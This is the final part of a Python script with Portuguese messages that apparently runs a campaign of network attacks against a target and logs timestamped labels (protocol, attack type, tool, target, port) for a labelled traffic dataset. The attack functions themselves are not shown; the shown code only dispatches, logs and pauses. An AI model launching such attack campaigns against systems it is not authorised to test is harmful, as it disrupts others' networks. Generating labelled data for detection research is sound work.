                ATTACKS[a["tipo"]](a, dur_s)
        except Exception as e:
            print("   ERRO no ataque %s: %s" % (a["tipo"], e), flush=True)
        fim = ts()
        print("<< FIM    %-14s" % a["tipo"], flush=True)
        log_label(args.labels, [ini, fim, proto, a["tipo"], a["ferramenta"], str(alvo), str(a.get("porta", "")), a["rotulo"]])
        # Recapturas em modo piloto: folga entre janelas (chave pilot_gap_s da campanha), para a cauda
        # do ataque e a reconexão de recuperação dos nós não caírem na janela seguinte.
        gap = float(cfg.get("pilot_gap_s", 0) or 0)
        if args.pilot and gap > 0:
            time.sleep(gap)

    print("Rótulos gravados em: %s" % os.path.abspath(args.labels), flush=True)

if __name__ == "__main__":
    main()
